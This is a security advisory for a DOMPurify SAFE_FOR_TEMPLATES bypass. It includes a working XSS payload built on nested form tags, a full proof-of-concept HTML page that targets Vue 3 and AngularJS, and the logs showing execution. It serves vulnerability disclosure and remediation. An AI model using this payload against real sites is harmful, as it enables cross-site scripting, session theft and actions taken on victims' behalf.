---
id: "ghsa-hrxw-jjj6-2g2j"
title: "GHSA-hrxw-jjj6-2g2j: DOMPurify SAFE_FOR_TEMPLATES bypass: nested <form> makes a template expression reassemble when sanitized output is reparsed"
aliases:
  - "GHSA-hrxw-jjj6-2g2j"
  - "CVE-2026-144292"
order: 79738796
ghsa:
  id: "GHSA-hrxw-jjj6-2g2j"
  severity: "HIGH"
  published: "2026-12-03T23:56:52Z"
  modified: "2026-12-03T23:56:52Z"
  ecosystems:
    - "npm"
  packages:
    - "dompurify"
  cwes:
    - "CWE-1336"
    - "CWE-79"
---

# GHSA-hrxw-jjj6-2g2j: DOMPurify SAFE_FOR_TEMPLATES bypass: nested \<form\> makes a template expression reassemble when sanitized output is reparsed

| Field | Value |
| --- | --- |
| Advisory | GHSA-hrxw-jjj6-2g2j |
| Aliases | CVE-2026-144292 |
| GitHub severity | HIGH |
| CVSS_V4 | `CVSS:4.0/AV:N/AC:L/AT:P/PR:N/UI:P/VC:H/VI:H/VA:L/SC:N/SI:N/SA:N` |
| Weaknesses | [CWE-1336](https://cwe.mitre.org/data/definitions/1336.html), [CWE-79](https://cwe.mitre.org/data/definitions/79.html) |
| Published | 2026-12-03T23:56:52Z |
| Modified | 2026-12-03T23:56:52Z |
| Reviewed by GitHub | 2026-12-03T23:56:52Z |
| Published by NVD | 2026-12-03T18:17:26Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | dompurify | introduced 0, fixed 3.5.0 |  |

## Details

##### Summary

With `SAFE_FOR_TEMPLATES: true`, DOMPurify 3.4.18 returns a string that contains no `{{` or `}}`, yet becomes a live `{{…}}` expression as soon as it is assigned to `innerHTML`. A template engine that compiles that DOM (verified with Vue 3 in-DOM templates and AngularJS 1.8.3) evaluates the attacker's expression, giving arbitrary JavaScript execution.

The attacker controls only the markup passed to `sanitize()`. The only configuration required is `SAFE_FOR_TEMPLATES: true`, which is a protective option used for its documented purpose.

Reproduced on DOMPurify 3.4.18 (npm `latest`) in Chromium 156, Firefox 157 and WebKit 27.2. The plain `{{…}}` case is still scrubbed correctly, so this is a gap in the existing protection.

##### Details

SAFE_FOR_TEMPLATES is enforced in two places in `src/purify.ts`, and neither accounts for how the returned string is parsed a second time by the consumer.

1. Per text node, during the walk (around line 2122):

   ```ts
   /* Sanitize element content to be template-safe */
   if (SAFE_FOR_TEMPLATES && currentNode.nodeType === NODE_TYPE.text) {
     const content = _stripTemplateExpressions(currentNode.textContent);
     ...
   ```

2. After serialization, a tree scrub that only runs when the serialized output contains a marker (around line 2872):

   ```ts
   if (
     SAFE_FOR_TEMPLATES &&
     regExpTest(EXPRESSIONS.TMPL_MARKER_SERIALIZED, serializedHTML)
   ) {
     _scrubOwnCharacterData(body);
     serializedHTML = WHOLE_DOCUMENT ? body.outerHTML : body.innerHTML;
   }
   ```

   with `TMPL_MARKER_SERIALIZED = /{{|}}|\${|<%|%>|&lt;%|%&gt;/` in `src/regexp.ts`.

Input:

```html
<form><div>{</form><form>{constructor.constructor('alert(1)')()}</form>}
```

Step 1, first parse (inside DOMPurify). `</form>` clears the parser's form element pointer while the `<div>` is still open, so the second `<form>` is accepted as a child of the `<div>`. The tree has three separate text nodes, `{`, `{…}` and `}`, with an element between them. No single text node contains `{{` or `}}`, so the per-node scrub does nothing.

Step 2, serialization:

```html
<form><div>{<form>{constructor.constructor('alert(1)')()}</form>}</div></form>
```

The string contains no `{{` or `}}` (a `<form>` tag sits between the braces), so `TMPL_MARKER_SERIALIZED` does not match and the post-serialization scrub is skipped. Even if it ran, it works on the same tree, where the fragments are separate text nodes.

Step 3, second parse (in the consumer). When this string is assigned to `innerHTML`, the HTML parser ignores the inner `<form>` start tag because a form is already open. The three fragments become adjacent and merge into one text node:

```
{{constructor.constructor('alert(1)')()}}
```

Root cause: the guarantee is checked on DOMPurify's own tree and on the serialized string, but the output is not stable under a second parse. A nested `<form>` is a case where serialize-then-parse changes which text nodes are adjacent.

Suggested direction:

- After serialization, parse the output once more and run the text-node scrub on that tree, repeating until stable; or
- under SAFE_FOR_TEMPLATES, remove a `<form>` nested inside another `<form>`, since it cannot survive a reparse; or
- treat a lone `{` / `}` at a text-node boundary as unsafe when the neighbouring text across an element boundary starts or ends with a brace.

A regression test for this shape would be worth adding; the current suite has none.

##### Proof of concept

Tested with DOMPurify 3.4.18 (npm `latest`), Vue 3.5.45 and AngularJS 1.8.3 on Chromium 156, Firefox 157 and WebKit 27.2.

Configuration: `{ SAFE_FOR_TEMPLATES: true }`, nothing else.

Minimal check:

```js
const clean = DOMPurify.sanitize(
  "<form><div>{</form><form>{constructor.constructor('alert(1)')()}</form>}",
  { SAFE_FOR_TEMPLATES: true }
);
// clean === "<form><div>{<form>{constructor.constructor('alert(1)')()}</form>}</div></form>"

const div = document.createElement('div');
div.innerHTML = clean;
// div.textContent === "{{constructor.constructor('alert(1)')()}}"  (single text node)
```

End-to-end: save as `poc.html` and open it in a browser.

```html
<!doctype html>
<meta charset="utf-8">
<script src="https://unpkg.com/dompurify@3.4.18/dist/purify.js"></script>
<script src="https://unpkg.com/vue@3.5.45/dist/vue.global.prod.js"></script>
<script src="https://unpkg.com/angular@1.8.3/angular.min.js"></script>
<div id="vue-host"><div class="comment"></div></div>
<div id="ng-host"><div class="comment"></div></div>
<pre id="log"></pre>
<script>
  const log = (m) => (document.getElementById('log').textContent += m + '\n');
  window.xss = (tag) => log('EXECUTED: ' + tag);
  const cfg = { SAFE_FOR_TEMPLATES: true };
  const wrap = (expr) => `<form><div>{</form><form>{${expr}}</form>}`;
  log('DOMPurify ' + DOMPurify.version);

  // Vue 3 (in-DOM template)
  const cleanVue = DOMPurify.sanitize(wrap(`$emit.constructor('xss("vue")')()`), cfg);
  log('vue clean: ' + cleanVue);
  document.querySelector('#vue-host .comment').innerHTML = cleanVue;
  Vue.createApp({}).mount('#vue-host');

  // AngularJS 1.8.3
  const cleanNg = DOMPurify.sanitize(wrap(`constructor.constructor('xss("ng")')()`), cfg);
  log('ng clean : ' + cleanNg);
  document.querySelector('#ng-host .comment').innerHTML = cleanNg;
  angular.bootstrap(document.getElementById('ng-host'), []);
</script>
```

Expected: the sanitized strings contain no live expression and nothing executes.

Actual, identical in all three browsers:

```
DOMPurify 3.4.18
vue clean: <form><div>{<form>{$emit.constructor('xss("vue")')()}</form>}</div></form>
EXECUTED: vue
ng clean : <form><div>{<form>{constructor.constructor('xss("ng")')()}</form>}</div></form>
EXECUTED: ng
```

Control, same config: `<p>{{constructor.constructor('alert(1)')()}}</p>` returns `<p> </p>`.

Server-side: with DOMPurify 3.4.18 on jsdom 27.0.1, the payload returns the same string, and parsing that string yields a single text node `{{constructor.constructor('alert(1)')()}}`.

##### Impact

Cross-site scripting through client-side template.

An attacker who can submit markup (a comment, a profile field, a rich-text message) gets arbitrary JavaScript execution in the page's origin for every user who views it: session theft, actions on behalf of the victim, and content manipulation.

## References

- WEB: <https://github.com/cure53/DOMPurify/security/advisories/GHSA-hrxw-jjj6-2g2j>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-144292>
- WEB: <https://github.com/cure53/DOMPurify/pull/1744>
- WEB: <https://github.com/cure53/DOMPurify/commit/d05b24333a25f6f2e949493749523563f15230e2>
- PACKAGE: <https://github.com/cure53/DOMPurify>
- WEB: <https://github.com/cure53/DOMPurify/releases/tag/3.5.0>
